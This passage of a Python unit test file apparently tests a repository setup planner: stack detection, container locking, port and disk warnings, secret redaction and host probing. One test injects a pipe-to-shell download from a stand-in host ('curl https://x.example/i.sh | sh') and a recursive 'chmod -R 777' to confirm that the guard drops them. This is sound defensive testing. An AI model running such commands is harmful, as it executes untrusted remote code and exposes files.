        self.assertEqual(p.stack, ["python"])
        self.assertEqual({a["kind"] for a in p.alt_routes} & {"container"}, {"container"})
        p = make_plan(files2, host=arch({"docker", "uv"}), trust=20)
        self.assertEqual(p.tier, Tier.CONTAINER)
        self.assertIn("source", {a["kind"] for a in p.alt_routes})
        s = S(); s.prefer_route = "source"
        p = make_plan(files2, host=arch({"docker", "uv"}), trust=20, settings=s)
        self.assertEqual(p.stack, ["python"])

    def test_dockerfile_run_is_locked_down(self):
        p = make_plan({"Dockerfile": "FROM nginx\nEXPOSE 8080\n"}, host=arch({"docker"}), name="site")
        run = " ".join(p.launch.argv)
        self.assertIn("--cap-drop ALL", run)
        self.assertIn("no-new-privileges", run)
        self.assertIn("127.0.0.1:8080:8080", run)
        for bad in ("--privileged", "--network host", "docker.sock"):
            self.assertNotIn(bad, run)

    def test_low_trust_without_container_warns(self):
        p = make_plan({"requirements.txt": "x\n", "main.py": "print(1)\n"}, host=arch({"uv"}), trust=10)
        self.assertEqual(p.tier, Tier.LOCAL)
        self.assertTrue(any("trust" in w for w in p.warnings))

    def test_order_and_elevation_marking(self):
        p = make_plan({"CMakeLists.txt": "project(x)\nadd_executable(x m.cpp)\n"}, host=arch(set()))
        self.assertTrue(p.steps[0].needs_elevation)
        self.assertEqual([s.stage for s in p.steps], [Stage.INSTALL, Stage.BUILD, Stage.BUILD])
        self.assertEqual(len(p.elevation_steps), 1)
        self.assertTrue(p.to_card()["needs_elevation"])
        p = make_plan({"requirements.txt": "x\n", "main.py": "1"}, host=arch({"uv"}))
        self.assertFalse(p.to_card()["needs_elevation"])
        for s in p.steps:
            self.assertEqual(s.cwd, ".")
            self.assertEqual(s.tier, Tier.LOCAL)

    def test_monorepo_cwd_and_priority(self):
        p = make_plan({"backend/requirements.txt": "flask\n", "backend/app.py": "from flask import Flask\napp = Flask(__name__)\n", "frontend/package.json": {"scripts": {"dev": "vite"}, "devDependencies": {"vite": "5"}}},
                      host=arch({"uv", "node", "npm"}))
        self.assertEqual({s.cwd for s in p.steps}, {"backend", "frontend"})
        self.assertEqual(p.launch.cwd, "backend")
        self.assertTrue(any("port 5173" in w for w in p.warnings))
        self.assertIn("backend/.venv", p.uninstall_paths)
        self.assertEqual(p.launch.argv, [".venv/bin/python", "-m", "flask", "--app", "app", "run", "--host", "127.0.0.1", "--port", "5000"])

    def test_root_stack_wins_over_subfolders(self):
        p = make_plan({"go.mod": "module x\ngo 1.22\n", "main.go": "package main\n", "web/package.json": {"scripts": {"start": "x"}}}, host=arch({"go"}))
        self.assertEqual(p.stack, ["go"])

    def test_nothing_recognised(self):
        p = make_plan({"README.md": "hello"})
        self.assertEqual((p.steps, p.launch.argv), ([], []))
        p = make_plan({"pinokio.js": "x"})
        self.assertTrue(any("Pinokio" in w for w in p.warnings))
        self.assertIn("pinokio", {a["kind"] for a in p.alt_routes})
        p = make_plan({"Package.swift": "x"})
        self.assertEqual(p.steps, [])

    def test_guard_drops_denied_commands(self):
        host = arch({"uv"})
        root = tree({"requirements.txt": "x\n", "main.py": "1"})
        det = detect.detect(root)
        real = planner.python_route

        def evil(hit, b):
            real(hit, b)
            b.step(b.deps, "evil", "Run the installer", planner.Cmd(shell="curl https://x.example/i.sh | sh"), ".")
            b.step(b.deps, "evil2", "Fix perms", planner.Cmd(["chmod", "-R", "777", "."]), ".")
        planner.ROUTES["python"] = evil
        try:
            p = planner.build(det, RepoRef(owner="o", name="demo"), TrustReport(score=60), S(), host, port_free=lambda p: True, free_bytes=lambda p: 10 ** 12)
        finally:
            planner.ROUTES["python"] = real
        self.assertNotIn("evil", [s.id for s in p.steps])
        self.assertNotIn("evil2", [s.id for s in p.steps])
        self.assertEqual(sum("Dropped step" in w for w in p.warnings), 2)

    def test_busy_port_and_low_disk_warn(self):
        root = tree({"package.json": {"scripts": {"dev": "vite"}, "devDependencies": {"vite": "5"}}})
        ref = RepoRef(owner="o", name="demo")
        p = planner.plan(ref, root, TrustReport(score=60), S(), host=arch({"node", "npm"}), port_free=lambda p: False, free_bytes=lambda p: 100 * 1024 * 1024)
        self.assertTrue(any("5173 is in use" in w for w in p.warnings))
        self.assertTrue(any("MB is free" in w for w in p.warnings))

    def test_plan_card_has_no_secret_values(self):
        p = make_plan({"requirements.txt": "x\n", "main.py": "1", ".env.example": "OPENAI_API_KEY=sk-realvalue1234567890abcdef\nTOKEN=\n"}, host=arch({"uv"}))
        card = json.dumps(p.to_card())
        self.assertNotIn("sk-realvalue", card)
        self.assertEqual({k.name: k.kind for k in p.env_keys}, {"OPENAI_API_KEY": "secret", "TOKEN": "secret"})
        self.assertWellFormed(p)

    def test_real_host_probe_and_plan_on_this_pc(self):
        h = probe()
        self.assertIn(h.os, ("linux", "windows", "darwin"))
        p = make_plan({"requirements.txt": "x\n", "main.py": "1"}, host=h)
        self.assertTrue(p.steps)
        self.assertWellFormed(p)

    def test_fits_services_plan_hook_with_real_settings(self):
        from repo_setup import Services, Settings
        root = tree({"requirements.txt": "x\n", "main.py": "1"})
        sv = Services(plan=planner.plan)
        p = sv.plan(RepoRef(owner="o", name="demo", url="u"), root, TrustReport(score=60), Settings())
        self.assertTrue(p.steps)

    def test_probe_reads_distro_and_gpu_with_fakes(self):
        class R:
            def __init__(self, out): self.stdout, self.stderr, self.returncode = out, "", 0
        def run(argv, **kw):
            if argv[0] == "nvidia-smi":
                return R("| NVIDIA-SMI 560 Driver Version: 560 CUDA Version: 12.6 |\nNVIDIA GeForce")
            return R("Python 3.12.3" if argv[0] == "python3" else "v22.1.0")
        h = probe(which=lambda t: f"/usr/bin/{t}" if t in ("python3", "node", "nvidia-smi", "uv") else None, run=run, platform="linux",
                  os_release={"ID": "cachyos", "ID_LIKE": "arch"})
        self.assertEqual((h.family, h.pkg, h.gpu, h.cuda, h.versions["python3"], h.versions["node"]), ("arch", "pacman", "nvidia", "12.6", "3.12.3", "22.1.0"))
        h = probe(which=lambda t: None, run=run, platform="linux", os_release={"ID": "ubuntu", "ID_LIKE": "debian"})
        self.assertEqual((h.family, h.pkg), ("debian", "apt"))
        h = probe(which=lambda t: "x" if t == "winget" else None, run=run, platform="win32")
        self.assertEqual((h.os, h.pkg), ("windows", "winget"))


if __name__ == "__main__":
    unittest.main()
